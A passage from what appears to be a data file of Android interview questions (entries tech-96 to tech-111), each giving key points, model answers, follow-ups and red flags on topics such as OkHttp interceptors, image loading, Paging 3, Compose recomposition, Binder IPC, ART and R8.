    followUp: `**Follow-up:** How do you verify your ViewModel was reconstructed after process death?
> After process death, \`SavedStateHandle\` has restored values but the ViewModel instance is new. Check by logging in \`init {}\` and inspecting \`SavedStateHandle\` for expected keys.`,
    redFlags: `- Only handles rotation and has never exercised a process-death round trip in their app
- Expects the ViewModel instance, singletons or an in-memory cache to survive process death
- Stores large objects, bitmaps or non-Parcelable data in \`SavedStateHandle\` / \`onSaveInstanceState\` and hits \`TransactionTooLargeException\``,
  },
  {
    id: 'tech-96',
    type: 'technical',
    num: 96,
    difficulty: 'M',
    star: true,
    section: 'Networking & Data',
    title: 'Application vs network interceptors in OkHttp: what is the difference?',
    tags: [ 'networking', 'okhttp', 'retrofit', 'interceptor' ],
    related: [ 'tech-19', 'tech-20', 'tech-164' ],
    keyPoints: `- OkHttp interceptors form a chain applied to every request/response: each link can rewrite the request, call \`chain.proceed()\` to hand it on (or short-circuit with its own response), then inspect or rewrite the response on the way back. Two types:
- **Application interceptors** (\`addInterceptor\`): run before the network. See the original request. Don't observe redirects or retries. Called once per \`call.execute()\`.
  - Use for: adding auth headers, logging request data, adding common headers
- **Network interceptors** (\`addNetworkInterceptor\`): run just before/after the actual TCP connection. Observe real wire data including redirects. Not called for cached responses.
  - Use for: monitoring actual bytes transferred, injecting headers that must be on the wire

\`\`\`kotlin
val client = OkHttpClient.Builder()
    .addInterceptor { chain ->
        val request = chain.request().newBuilder()
            .header("Authorization", "Bearer $token")
            .build()
        chain.proceed(request)
    }
    .build()
\`\`\``,
    answer: `- Default to an application interceptor for app concerns: auth headers, common headers, request logging
- Use a network interceptor only when you must see what actually hits the wire — redirects, real bytes
- Keep token-refresh-and-retry logic application-side (or in an \`Authenticator\`), never per network hop`,
    followUp: `**Follow-up:** How would you implement automatic token refresh using an interceptor?
> In an application interceptor: proceed with the request → if 401, refresh the token → retry the request with the new token. Use a \`Mutex\` to prevent concurrent refresh races.`,
    redFlags: `- Adds auth headers in Retrofit \`@Headers\` annotation (not dynamic, can't rotate tokens)
- Registers a body-level logging interceptor as a network interceptor in release builds, leaking tokens and PII to logcat`,
  },
  {
    id: 'tech-97',
    type: 'technical',
    num: 97,
    difficulty: 'M',
    star: false,
    section: 'Networking & Data',
    title: 'How does Coil or Glide load and cache images?',
    tags: [ 'coil', 'glide', 'images', 'caching', 'performance' ],
    related: [ 'ds-23', 'sd-3', 'tech-34', 'tech-98' ],
    keyPoints: `- Image loading libraries (Coil, Glide, Picasso) handle: async download, decoding, resizing to display size, and multi-level caching.
- **Caching layers:**
  1. **Memory cache**: decoded \`Bitmap\` objects in RAM — instant access, LRU eviction
  2. **Disk cache**: raw or transformed bytes on storage — avoids re-downloading, survives process kill
- **Coil** (Kotlin-first, Coroutines-based): \`AsyncImage(model = url, ...)\` in Compose or \`imageView.load(url)\`. Integrates with \`OkHttpClient\` for HTTP cache-control headers.
- **Glide**: Java-based, mature, powerful with custom \`ModelLoader\` and \`Transformation\` APIs.
- Both: lifecycle-aware (pause on stop, cancel on destroy), crossfade, placeholder/error images, resize/crop transformations.

\`\`\`kotlin
// Coil in Compose
AsyncImage(
    model = ImageRequest.Builder(context)
        .data(url)
        .crossfade(true)
        .build(),
    contentDescription = "User avatar"
)
\`\`\``,
    answer: `- Two tiers: decoded \`Bitmap\`s in an LRU memory cache, then disk bytes that outlive the process
- Pipeline is fetch, decode, resize toward the view size; both libs cancel work on destroy
- \`Coil\`: coroutines, \`AsyncImage\`/\`load\`, \`OkHttp\` cache headers. \`Glide\`: \`ModelLoader\`/\`Transformation\``,
    followUp: `**Follow-up:** Why does Glide need a \`RequestManager\` tied to a lifecycle?
> So it can automatically pause loading when the UI is stopped and cancel in-flight requests when the Activity/Fragment is destroyed — prevents crashes from updating destroyed views.`,
    redFlags: `- Manually loads bitmaps on the main thread
- Creates a new \`OkHttpClient\` per image load instead of sharing one`,
  },
  {
    id: 'tech-98',
    type: 'technical',
    num: 98,
    difficulty: 'M',
    star: true,
    section: 'Performance & Security',
    title: 'How do you load large bitmaps without an `OutOfMemoryError`?',
    tags: [ 'memory', 'bitmap', 'oom', 'performance' ],
    related: [ 'tech-34', 'tech-97' ],
    keyPoints: `- Bitmaps are large: a 12MP photo = 12M × 4 bytes (ARGB_8888) ≈ 48MB in RAM — far larger than most heap budgets.
- **Root causes of OOM:**
  - Loading full-resolution images without downsampling to display size
  - Caching too many bitmaps without respecting available memory
  - Holding references to large bitmaps after the view is gone
- **Solutions:**
  - \`BitmapFactory.Options.inSampleSize\`: load a scaled-down version — halving both dimensions = 4× smaller
  - \`BitmapFactory.Options.inPreferredConfig = RGB_565\`: 2 bytes/pixel instead of 4 — half the memory (no alpha)
  - Use image loading libraries (Coil/Glide) — they handle sampling and caching automatically
  - \`bitmap.recycle()\` for explicitly managed bitmaps (rarely needed with modern GC)`,
    answer: `- Always decode at display size, never at source size
- Let an image library (Coil/Glide) own decoding, pooling and caching instead of hand-rolling it
- Size in-memory caches from available memory, and profile native memory for bitmap OOMs`,
    followUp: `**Follow-up:** How does Android's memory model handle bitmaps since Android 8.0?
> Since Oreo, Bitmap pixel data is allocated in native memory (not Java heap). Bitmaps are still GC'd when the Java object is collected. This reduces Java heap pressure but native heap is still bounded — OOM is still possible.

**Follow-up:** How do you decode a large bitmap efficiently with inSampleSize?`,
    redFlags: `- Loads full-resolution images directly into an \`ImageView\` without sampling
- Thinks \`bitmap.recycle()\` is required for every bitmap in modern Android`,
  },
  {
    id: 'tech-99',
    type: 'technical',
    num: 99,
    difficulty: 'M',
    star: false,
    section: 'Android Core',
    title: 'Activity Context vs Application Context: when does it matter?',
    tags: [ 'context', 'memory-leak', 'fundamentals' ],
    related: [ 'tech-85', 'tech-95' ],
    keyPoints: `- Android has a hierarchy of \`Context\` objects: \`Application\` → \`Activity\` → \`Service\`.
- **Application Context** (\`applicationContext\`): tied to the app process lifetime. Safe to hold long-term in singletons.
- **Activity Context** (\`this\` in Activity): tied to the Activity lifecycle. Holds a reference to the window, theme, and view hierarchy.

| Operation | Correct Context |
|---|---|
| Inflate layouts / show dialogs | Activity context |
| Start a Service / Broadcast | Either |
| Room database / SharedPreferences | Application context |
| Singleton holding context | Application context (avoids memory leak) |
| \`getSystemService(WINDOW_SERVICE)\` | Activity context |

- **Memory leak**: passing Activity context to a singleton → singleton outlives Activity → GC can't collect Activity (and its entire view tree).`,
    answer: `- Application context spans the whole process — safe to hold in singletons
- Activity context carries window, theme, view tree — required for inflating or dialogs
- An Activity leaked into a singleton pins its view tree; Room/SharedPrefs prefer Application`,
    followUp: `**Follow-up:** Can you get \`ApplicationContext\` inside a ViewModel?
> Yes — inject \`Application\` or use \`AndroidViewModel\` which provides it. Never reference Activity from ViewModel — ViewModel outlives Activity on config changes.

**Follow-up:** What is the difference between Activity Context and Application Context for leak risk?`,
    redFlags: `- Passes Activity context to a singleton
- Uses Activity context for long-lived objects like Room database or image loading singletons`,
  },
  {
    id: 'tech-100',
    type: 'technical',
    num: 100,
    difficulty: 'M',
    star: true,
    section: 'Networking & Data',
    title: 'Preferences DataStore vs Proto DataStore: when do you use each?',
    tags: [ 'datastore', 'preferences', 'storage', 'coroutines', 'palo-alto' ],
    related: [ 'tech-19', 'tech-101' ],
    keyPoints: `- DataStore: Jetpack replacement for \`SharedPreferences\`. Two variants:
  - **Preferences DataStore**: schema-less key-value store using typed \`Preferences.Key<T>\`. Similar to SharedPreferences but fully async.
  - **Proto DataStore**: schema-defined via Protocol Buffers. Type-safe, versioned, recommended for complex structured data.
- **Key advantages over SharedPreferences:**
  - Async by default (Kotlin coroutines + Flow) — no \`apply()\`/\`commit()\` ambiguity
  - Atomic writes — no corruption risk from \`apply()\` then crash
  - Flow-based reading — reactive, no callbacks

\`\`\`kotlin
val Context.dataStore by preferencesDataStore(name = "settings")
val DARK_MODE = booleanPreferencesKey("dark_mode")

// Write
context.dataStore.edit { prefs -> prefs[DARK_MODE] = true }

// Read as Flow
val isDark: Flow<Boolean> = context.dataStore.data.map { it[DARK_MODE] ?: false }
\`\`\``,
    answer: `- Preferences variant: schema-less but typed via \`Preferences.Key<T>\`, fully asynchronous
- Proto variant: schema comes from Protocol Buffers, typed and versioned, for structured data
- Against \`SharedPreferences\`: coroutine + \`Flow\` reads, atomic writes, no \`apply()\` corruption`,
    followUp: `**Follow-up:** When would you still use SharedPreferences over DataStore?
> Only in legacy code where async migration isn't worth the churn, or when integrating with libraries that require SharedPreferences directly. All new code should use DataStore.

**Follow-up:** How does Preferences DataStore differ from Proto DataStore in type safety?`,
    redFlags: `- Still creates new \`SharedPreferences\` usage in modern code
- Uses \`commit()\` on the main thread`,
  },
  {
    id: 'tech-101',
    type: 'technical',
    num: 101,
    difficulty: 'M',
    star: true,
    section: 'Networking & Data',
    title: 'How does Paging 3 work?',
    tags: [ 'paging', 'jetpack', 'recycler', 'compose' ],
    related: [ 'tech-8', 'tech-72', 'tech-19' ],
    keyPoints: `- Paging 3: Jetpack library for loading large datasets incrementally. Kotlin coroutines + Flow based. Three layers: **repository** (\`PagingSource\`, \`RemoteMediator\`), **ViewModel** (\`Pager\` → \`Flow<PagingData>\`), **UI** (\`LazyPagingItems\` / \`PagingDataAdapter\`).
- **\`PagingSource<Key, Value>\`**: defines how to load a single page. Override \`load(params)\` — returns \`LoadResult.Page\` with data + next/prev keys, or \`LoadResult.Error\` on failure. Also override \`getRefreshKey(state)\` (usually from \`state.anchorPosition\`) so a refresh reloads around where the user is instead of jumping to the top.
- **\`Pager\`**: \`Pager(PagingConfig(pageSize = 20, prefetchDistance = …, enablePlaceholders = false)) { source }\` exposes \`.flow: Flow<PagingData<T>>\`. The factory lambda must return a **new** \`PagingSource\` each time — a source is single-use and is replaced on every invalidation.
- **Invalidation**: a Room DAO returning \`PagingSource<Int, Entity>\` invalidates itself when the table changes; a hand-written source calls \`invalidate()\` (e.g. on pull-to-refresh), which makes the \`Pager\` create a fresh one.
- **\`cachedIn(viewModelScope)\`**: caches loaded pages in the ViewModel so rotation re-collects without reloading, and lets several collectors share one stream. Apply \`map\`/\`filter\` on \`PagingData\` **before** \`cachedIn\`, and never collect a \`PagingData\` twice without it.
- **\`RemoteMediator\`**: for network + local DB hybrid (offline-first). Loads pages from network into Room; UI always reads from Room. \`load(loadType, state)\` handles REFRESH / PREPEND / APPEND when the local cache hits a boundary; \`initialize()\` decides whether to refresh on launch.
- **UI side:** Compose: \`collectAsLazyPagingItems()\`, then \`items(count = items.itemCount, key = items.itemKey { it.id })\` and \`items[index]\` (which also triggers prefetch). RecyclerView: \`PagingDataAdapter\` with a \`DiffUtil.ItemCallback\`. Both expose \`loadState\` (\`refresh\`, \`append\`, \`prepend\` → \`Loading\` / \`Error\` / \`NotLoading\`) and \`retry()\` / \`refresh()\`.

\`\`\`kotlin
class FeedViewModel(repo: FeedRepository) : ViewModel() {
    val feed: Flow<PagingData<Post>> = Pager(PagingConfig(pageSize = 20)) { repo.postsSource() }
        .flow
        .map { page -> page.filter { !it.hidden } } // transform before caching
        .cachedIn(viewModelScope)                    // survives rotation, shared
}

@Composable
fun FeedScreen(vm: FeedViewModel) {
    val posts = vm.feed.collectAsLazyPagingItems()
    LazyColumn {
        items(count = posts.itemCount, key = posts.itemKey { it.id }) { i ->
            posts[i]?.let { PostRow(it) } ?: PostPlaceholder()
        }
        if (posts.loadState.append is LoadState.Error) item { RetryRow(onClick = posts::retry) }
    }
}
\`\`\``,
    answer: `- Use Paging 3 for any unbounded list instead of a hand-rolled scroll listener
- Network-only list → a \`PagingSource\`; offline-capable list → Room \`PagingSource\` + \`RemoteMediator\`
- Always render \`LoadState\` (loading, error, retry) — the library hands it to you`,
    followUp: `**Follow-up:** With \`RemoteMediator\`, what must you persist besides the items themselves?
> Remote keys — the next/previous network page key per item or per query (typically a \`RemoteKeys\` table written in the same transaction). Without them the mediator cannot know which network page follows the last cached row after process death, and APPEND/PREPEND breaks.

**Follow-up:** How does a Compose screen that consumes PagingData recompose when items refresh?`,
    redFlags: `- Implements manual pagination with a scroll listener and offset counter
- Doesn't handle \`LoadState\` in the UI — no loading spinner or error message`,
  },
  {
    id: 'tech-102',
    type: 'technical',
    num: 102,
    difficulty: 'H',
    star: true,
    section: 'Architecture',
    title: 'How do you structure a multi-module Android app?',
    tags: [ 'multi-module', 'architecture', 'gradle', 'modularization' ],
    related: [ 'sd-20', 'sd-23', 'tech-53', 'tech-54', 'tech-46', 'tech-157' ],
    keyPoints: `- Multi-module: splitting the app into separate Gradle modules (\`:app\`, \`:feature:feed\`, \`:core:network\`, \`:core:ui\`, etc.) instead of one monolithic \`:app\`.
- **Benefits:**
  - Faster incremental builds — only rebuild changed modules
  - Enforced layer boundaries — \`:feature:checkout\` can't accidentally depend on \`:feature:profile\`
  - Parallel module compilation
  - Team ownership — each module can have a clear owner
  - Enables Play Feature Delivery (download optional features on demand)
- **Common structure:**
  - \`:app\` — thin shell, Activity entrypoints, DI setup
  - \`:feature:X\` — UI + ViewModel for a feature area
  - \`:core:network\` — Retrofit, OkHttp, API interfaces
  - \`:core:domain\` — use cases, domain models (pure Kotlin, no Android)
  - \`:core:ui\` — shared Compose components, theme
  - \`:core:data\` — repositories, Room, DataStore
- **Navigation**: feature modules expose route constants; \`:app\` or a \`:core:navigation\` module owns the \`NavHost\`.`,
    answer: `- Split one \`:app\` into \`:feature:X\` plus \`:core:network/data/domain/ui\`; \`:app\` stays a thin shell
- Wins: incremental and parallel builds, boundaries a compiler enforces, clear module owners
- \`:core:domain\` is pure Kotlin; features expose routes, \`NavHost\` sits in \`:app\` or \`:core:navigation\``,
    followUp: `**Follow-up:** How do you share a ViewModel across feature modules?
> Scope it to a \`NavGraph\` (\`navGraphViewModel()\`) or use an application-level state holder in a shared \`:core\` module. Feature modules must not directly import each other.

**Asked as: What is multi-module Android architecture? What are the benefits and how do you structure modules?**`,
    redFlags: `- Everything in one \`:app\` module
- Circular dependencies between modules
- Feature modules that import other feature modules directly`,
  },
  {
    id: 'tech-104',
    type: 'technical',
    num: 104,
    difficulty: 'M',
    star: false,
    section: 'Android Core',
    title: 'How do you make a Compose UI accessible?',
    tags: [ 'accessibility', 'a11y', 'compose', 'talkback' ],
    related: [ 'tech-119', 'tech-85' ],
    keyPoints: `- Android Accessibility enables users with disabilities to use apps via assistive technologies like **TalkBack** (screen reader) and **Switch Access** (motor impairment).
- **Key practices:**
  - \`contentDescription\`: text TalkBack reads for icons and images. Set to \`null\` for decorative elements.
  - Minimum touch target: 48dp × 48dp
  - Logical focus order — swipe/tab order must match visual reading order
  - Don't rely on color alone to convey information
- **In Compose:**
  - \`Modifier.semantics { }\`: add or merge accessibility information
  - \`role = Role.Button\`: tells TalkBack how to announce the element
  - \`mergeDescendants = true\`: merge child semantics into parent for complex components

\`\`\`kotlin
Icon(
    painter = painterResource(R.drawable.ic_close),
    contentDescription = "Close dialog"  // required for non-decorative icons
)

Box(
    Modifier.semantics {
        role = Role.Button
        contentDescription = "Play video"
    }
)
\`\`\``,
    answer: `- Treat accessibility as a definition-of-done item for every screen, not a later audit
- Give every interactive element a label, a role and a 48dp target; merge semantics so TalkBack reads one sensible unit
- Verify by actually navigating with TalkBack, backed by automated checks in tests`,
    followUp: `**Follow-up:** How do you test accessibility in your app?
> Enable TalkBack on a device and navigate by swiping. Use the Accessibility Scanner app (Google) to auto-detect issues. In Compose: \`composeTestRule.onNode(hasContentDescription("...")).assertIsDisplayed()\`.`,
    redFlags: `- Never tested with TalkBack
- Omits \`contentDescription\` on icon-only buttons
- Hard-codes touch targets smaller than 48dp`,
  },
  {
    id: 'tech-105',
    type: 'technical',
    num: 105,
    difficulty: 'M',
    star: false,
    section: 'Android Core',
    title: 'What are Gradle build variants?',
    tags: [ 'gradle', 'build-variants', 'build-types', 'flavors' ],
    related: [ 'tech-84', 'tech-163', 'tech-106' ],
    keyPoints: `- **Build Types**: define build behavior. Defaults: \`debug\` (debuggable, no minification) and \`release\` (minified, signed). Can add custom types like \`staging\` or \`benchmark\`.
- **Product Flavors**: define different versions of the same app. Grouped into \`flavorDimensions\`.
  - Example: \`free\` vs \`paid\`, or \`mock\` vs \`prod\` (backend environment)
- **Build Variant**: the combination of a build type + product flavor — e.g., \`prodRelease\`, \`mockDebug\`.
- **\`BuildConfig\`**: auto-generated class with one set of fields per variant. Add custom fields via \`buildConfigField\`.

\`\`\`kotlin
flavorDimensions += "env"
productFlavors {
    create("prod") {
        dimension = "env"
        buildConfigField("String", "BASE_URL", ""https://api.prod.com"")
    }
    create("mock") {
        dimension = "env"
        buildConfigField("String", "BASE_URL", ""http://localhost:8080"")
    }
}
\`\`\``,
    answer: `- Build types answer "how is it built" (debuggable, minified, signed); flavors answer "which app or environment"
- Keep flavor dimensions few — variants multiply and slow every build
- Put per-variant values in \`buildConfigField\`/resources, never \`if (BuildConfig.FLAVOR == ...)\` scattered in code`,
    followUp: `**Follow-up:** How do you use source sets to have flavor-specific implementations?
> Source sets merge rather than override: a class with the same package+name in both \`src/main/java/\` and \`src/prod/java/\` is a duplicate-class build error. Keep the shared interface in main, give each flavor source set its own implementation class, and each variant compiles exactly one — that is the flavor-specific pattern.`,
    redFlags: `- Hardcodes environment URLs in main source code
- Adds a new flavor dimension for every toggle and ends up with dozens of variants`,
  },
  {
    id: 'tech-106',
    type: 'technical',
    num: 106,
    difficulty: 'M',
    star: false,
    section: 'Android Core',
    title: 'What problem does a Gradle version catalog solve?',
    tags: [ 'gradle', 'version-catalog', 'dependency-management', 'build' ],
    related: [ 'tech-84', 'tech-105' ],
    keyPoints: `- **Version Catalog** (\`gradle/libs.versions.toml\`): a centralized dependency declaration file — defines versions, libraries, and plugins once, referenced by type-safe accessors in all \`build.gradle.kts\` files.
- **Problem it solves**: in multi-module projects, each module previously declared its own dependency strings. Version drift between modules caused subtle bugs. Copy-pasting version strings was error-prone.
- **Structure:**

\`\`\`toml
[versions]
kotlin = "2.0.0"
compose = "1.7.0"

[libraries]
compose-ui = { group = "androidx.compose.ui", name = "ui", version.ref = "compose" }
kotlin-stdlib = { module = "org.jetbrains.kotlin:kotlin-stdlib", version.ref = "kotlin" }

[plugins]
android-application = { id = "com.android.application", version = "8.4.0" }
\`\`\`

- **Usage in module**: \`implementation(libs.compose.ui)\` — compile-time checked accessor.
- Tooling: Renovate, Dependabot, and the Gradle Versions plugin can all auto-update \`.toml\` files.`,
    answer: `- Adopt a version catalog as soon as there is more than one module
- Put only coordinates and versions in it; shared build logic goes in convention plugins
- Let Renovate or Dependabot bump the catalog so upgrades land as one reviewable change`,
    followUp: `**Follow-up:** What's the difference between version catalog and \`buildSrc\`?
> \`buildSrc\` is a Gradle subproject for sharing build logic (custom tasks, convention plugins). Version catalog is purely for dependency declarations — simpler, no Kotlin code. They're complementary: version catalog for versions, \`buildSrc\`/convention plugins for reusable build logic.`,
    redFlags: `- Still uses a \`Versions.kt\` file in \`buildSrc\` instead of the official TOML catalog
- Pins the same library to different versions in different modules "because it works"`,
  },
  {
    id: 'tech-107',
    type: 'technical',
    num: 107,
    difficulty: 'H',
    star: true,
    section: 'Kotlin',
    title: 'How does Kotlin compile `suspend` functions?',
    tags: [ 'coroutines', 'kotlin', 'internals', 'advanced', 'cps' ],
    related: [ 'tech-13', 'tech-14', 'tech-112' ],
    keyPoints: `- The Kotlin compiler transforms every \`suspend\` function using **Continuation Passing Style (CPS)**: the function receives an additional \`Continuation<T>\` parameter — a callback invoked when the function completes or resumes.
- Each \`suspend\` function is compiled into a **state machine** — a class implementing \`Continuation\` with a \`label\` field tracking the last suspension point. \`resumeWith()\` re-enters the function at the correct label.

\`\`\`kotlin
// Source
suspend fun fetchUser(): User {
    val token = getToken()       // suspension point 0 → 1
    return api.getUser(token)    // suspension point 1 → DONE
}

// Simplified compiled form
fun fetchUser(cont: Continuation<User>): Any? {
    val state = cont as? FetchState ?: FetchState(cont)
    when (state.label) {
        0 -> { state.label = 1; return getToken(state) }
        1 -> { val token = state.result as String
               state.label = 2; return api.getUser(token, state) }
    }
}
\`\`\`

- **Suspension**: when a coroutine suspends, its stack frame is saved as a heap object (the \`Continuation\`). The thread is released immediately — returning \`COROUTINE_SUSPENDED\`.
- **Scheduling**: a \`CoroutineDispatcher\` decides which thread calls \`continuation.resume()\`. No thread is held during suspension.`,
    answer: `- CPS: the compiler threads a hidden \`Continuation<T>\` callback through every suspend call
- Body becomes a state machine; \`label\` marks where \`resumeWith()\` re-enters
- Suspending moves the frame into a heap Continuation, returns \`COROUTINE_SUSPENDED\`, frees the thread`,
    followUp: `**Follow-up:** Why are coroutines far cheaper than threads?
> A suspended coroutine is just a heap object. No OS thread is blocked. Millions of coroutines can coexist where only thousands of threads are feasible.

**Follow-up:** How does the compiler implement the CPS transform for a suspend function?`,
    redFlags: `- Thinks coroutines are syntactic sugar with no runtime machinery
- Believes a thread is blocked during \`delay()\` or network IO`,
  },
  {
    id: 'tech-108',
    type: 'technical',
    num: 108,
    difficulty: 'H',
    star: true,
    section: 'Jetpack',
    title: 'How does Compose decide what recomposes?',
    tags: [ 'compose', 'internals', 'recomposition', 'slot-table', 'stability', 'compiler' ],
    related: [ 'tech-120', 'tech-138', 'tech-198', 'tech-92', 'tech-207' ],
    keyPoints: `- **Compiler plugin**: every \`@Composable\` function is rewritten to take a hidden \`Composer\` plus \`$changed\` bitmask parameters, and its body is wrapped in **groups**. The bitmask lets a caller tell a callee "this argument is known unchanged/static" so the callee can skip without re-comparing.
- **Slot table**: the runtime records the tree of groups, their arguments and \`remember\`ed values in a flat slot table (classically a gap buffer, so inserts/removes at the current position are cheap). Initial composition writes it; recomposition walks it and diffs.
- **Snapshot system**: \`mutableStateOf\` and friends are snapshot state objects. During composition Compose registers a read observer, so every \`State.value\` read is recorded against the **recompose scope** that read it. A write applies to the global snapshot and invalidates exactly those scopes — not the whole tree.
- **Restartable vs skippable**: a restartable function is its own recompose scope (it can be re-run on its own when state it read changes). A skippable function may be bypassed when its arguments are equal to the stored ones. Inline composables (\`Column\`, \`Row\`, \`Box\`) are not restartable, so a state read inside them invalidates the enclosing function.
- **Stability** decides how arguments are compared:
  - \`@Immutable\`: all public properties never change after construction
  - \`@Stable\`: may change, but every change is observable to Compose (via snapshot state), and \`equals\` is consistent
  - Primitives, \`String\`, function types and snapshot state are stable. \`List\`/\`Map\` interfaces and classes from modules the Compose compiler did not process are inferred unstable unless annotated or listed in a stability configuration file
  - Since strong skipping became the default (Kotlin 2.0.20 Compose compiler), unstable arguments no longer block skipping — they are compared by instance identity instead of \`equals\` (tech-198)
- **Compiler reports**: \`composeCompiler { reportsDestination = layout.buildDirectory.dir("compose_compiler"); metricsDestination = ... }\` in Gradle emits per-function restartable/skippable status and per-class stability inference — the evidence for any stability argument

\`\`\`kotlin
// Only the Text's scope reads count.value, so only it is invalidated on click
@Composable fun Counter() {
    val count = remember { mutableIntStateOf(0) }
    Column {               // inline: not its own scope
        Header()           // skipped: no params, nothing it reads changed
        Text("\${count.intValue}")
        Button(onClick = { count.intValue++ }) { Text("+") }
    }
}
\`\`\``,
    answer: `- The compiler plugin threads a \`Composer\` and \`$changed\` bitmasks through every composable and wraps bodies in groups stored in a slot table
- Snapshot state records which recompose scope read each value; a write invalidates only those scopes
- On recomposition a skippable call is bypassed when its arguments match the stored ones — stability decides \`equals\` vs identity`,
    followUp: `**Follow-up:** What does \`@Stable\` actually promise to the Compose compiler?
> Two instances that compare equal produce equal composition results, and public property changes always trigger recomposition. The compiler can then trust those properties won't silently change without notifying Compose.

**Follow-up:** What does "restartable but not skippable" mean in a compiler report?
> The function is its own recompose scope, but some parameter is unstable so it must re-run whenever its caller does. Under strong skipping this mostly disappears; without it, the fix is a stable parameter type.

**Asked as: Compose internals: how do the compiler plugin, slot table and snapshot system decide what recomposes and what is skipped?**`,
    redFlags: `- Thinks all composables always recompose when parent recomposes, or that Compose redraws everything like \`View.invalidate()\`
- Mutates a \`mutableListOf()\` held in state and wonders why the UI never updates — the snapshot system only sees writes to \`State\` objects
- Argues about stability from intuition instead of reading the compiler reports`,
  },
  {
    id: 'tech-109',
    type: 'technical',
    num: 109,
    difficulty: 'H',
    star: false,
    section: 'Android Core',
    title: 'How does Binder IPC work?',
    tags: [ 'binder', 'ipc', 'aidl', 'internals', 'android' ],
    related: [ 'tech-86', 'tech-95' ],
    keyPoints: `- **Binder**: Android's primary IPC kernel driver. Transfers data between processes using a shared kernel buffer mapped into both processes via \`mmap\` — avoids a double copy (unlike socket/pipe IPC).
- **Call flow**: client calls a proxy method → marshals args into a \`Parcel\` → Binder driver copies Parcel into the kernel buffer → server's Binder thread pool picks it up → unmarshals and dispatches → result travels back the same way.
- **AIDL** (Android Interface Definition Language): defines the IPC interface in a \`.aidl\` file. The build system generates a **Proxy** (client-side stub) and **Stub** (server-side abstract class) in Java/Kotlin.
- **Transaction limit**: ~1MB per Binder transaction. Passing large bitmaps or arrays throws \`TransactionTooLargeException\`. Use \`ContentProvider\` + \`ParcelFileDescriptor\` (file descriptor over Binder) for large data.
- **Thread pool**: each process has a Binder thread pool (max 15 threads) to serve incoming calls. \`oneway\` AIDL methods are fire-and-forget — no return, no blocking of the client.
- **Security**: Binder exposes \`Binder.getCallingUid()\` / \`getCallingPid()\` — used by system services for permission checks without trusting the caller.`,
    answer: `- Budget every cross-process call: it is a synchronous kernel round trip with a ~1MB shared ceiling
- Move bulk data by file descriptor, not by value in a Parcel
- Check the caller's UID in any exported Binder service; never trust arguments alone`,
    followUp: `**Follow-up:** How does \`ContentProvider\` avoid the 1MB Binder limit?
> It returns a \`ParcelFileDescriptor\` over Binder — just the file descriptor, not the data. The client reads from the file/pipe directly, bypassing the Binder transaction buffer entirely.

**Follow-up:** What are the limits of Binder transactions, and where does AIDL fit in?`,
    redFlags: `- Thinks Binder is just RPC with no understanding of the kernel mechanism
- Passes bitmaps or large lists through Intent extras or saved state and ships \`TransactionTooLargeException\``,
  },
  {
    id: 'tech-110',
    type: 'technical',
    num: 110,
    difficulty: 'H',
    star: true,
    section: 'Performance & Security',
    title: 'How does the ART runtime execute code?',
    tags: [ 'art', 'runtime', 'jit', 'aot', 'performance', 'internals', 'baseline-profile' ],
    related: [ 'tech-34', 'tech-114' ],
    keyPoints: `- **Dalvik** (pre-Android 5): JIT-only interpreter. Bytecode compiled to native at runtime, fresh every launch.
- **ART evolution:**
  - **Android 5-6**: AOT-only. Full \`.dex\` → native compilation at install (\`dex2oat\`). Fast execution, but slow installs and large storage footprint.
  - **Android 7+**: Hybrid JIT + AOT. App starts with interpreted/JIT execution. The runtime collects a **profile** (.prof) of hot methods. A background \`dex2oat\` job compiles hot code to native. Balances install speed vs runtime performance.
  - **Android 9+**: Profile-guided optimization. Apps can ship **Baseline Profiles** (pre-built \`.prof\`) — ART compiles them at install so first-launch code is already optimized.

\`\`\`
Install → JIT (collect profile) → background dex2oat → AOT compiled methods
            ↑
    Baseline Profile: skip JIT for critical paths at first launch
\`\`\`

- **Baseline Profiles**: defined in \`src/main/baseline-prof.txt\` or generated by Macrobenchmark. Distributed in the APK. Reduces cold startup time and first-scroll jank.`,
    answer: `- Dalvik interpreted and JIT-compiled afresh each launch; Android 5–6 ART did full \`dex2oat\` AOT
- That AOT ran fast but installed slowly and ate storage, so Android 7+ mixes JIT with a hot \`.prof\`
- Android 9+ is profile-guided: a shipped Baseline Profile means first launch is already optimized`,
    followUp: `**Follow-up:** Why does ART recompile after an OTA update?
> The OTA may change the ART runtime itself. On the first boot post-OTA, ART recompiles apps in the background using their saved profiles — users get fast execution after the first boot without reinstalling.

**Follow-up:** How does the ART runtime work with AOT-compiled and JIT-compiled code?`,
    redFlags: `- Thinks ART is AOT-only (ignores the JIT + profile hybrid since Android 7)`,
  },
  {
    id: 'tech-111',
    type: 'technical',
    num: 111,
    difficulty: 'H',
    star: true,
    section: 'Performance & Security',
    title: 'How does R8 shrink and obfuscate your app?',
    tags: [ 'r8', 'proguard', 'obfuscation', 'shrinking', 'build', 'security', 'notion', 'palo-alto' ],
    related: [ 'tech-84', 'tech-163', 'tech-63', 'tech-210' ],
    keyPoints: `- **R8 vs ProGuard**: ProGuard is a separate, general-purpose Java bytecode tool; R8 is Google's replacement built into AGP (the default since AGP 3.4). It shrinks, optimizes, obfuscates **and** dexes/desugars in one step instead of ProGuard-then-D8, reads the same \`proguard-rules.pro\` syntax, and usually produces smaller output. Enabled per build type with \`isMinifyEnabled = true\` (plus \`isShrinkResources = true\` for unused resources).
- Three passes over the whole program:
  1. **Shrinking** (tree-shaking): removes unreachable classes, methods, fields. Starts from entry points declared in the manifest (Activities, Services, etc.) and from keep rules.
  2. **Obfuscation**: renames classes/methods/fields to short names (\`a\`, \`b\`, \`c\`) — reduces binary size, complicates decompilation.
  3. **Optimization**: inlines methods, removes dead code branches, merges classes, simplifies control flow.
- **Full mode** (the default since AGP 8.0; \`android.enableR8.fullMode=false\` reverts to ProGuard-compatible mode): stops keeping things ProGuard implicitly kept — e.g. default constructors and generic \`Signature\`/annotation attributes of classes that are not themselves kept. Reflection-heavy code that "worked under ProGuard" breaks here first; Gson \`TypeToken\` generics and models created via \`Class.newInstance\` are the classic cases.
- **Keep rules** (\`proguard-rules.pro\`): tell R8 what to preserve.
  - \`@Keep\`: annotation on a class/member — survives shrinking and renaming
  - \`-keep class com.example.Model { *; }\` — preserve class and all members
  - \`-keepclassmembers\` — preserve members only if the class itself survives
  - \`-keepnames\` / \`-keepclassmembernames\` — preserve names but still allow removal if unused
  - Library \`consumer-rules.pro\` (\`consumerProguardFiles\`): rules bundled inside AARs, automatically applied to consuming apps
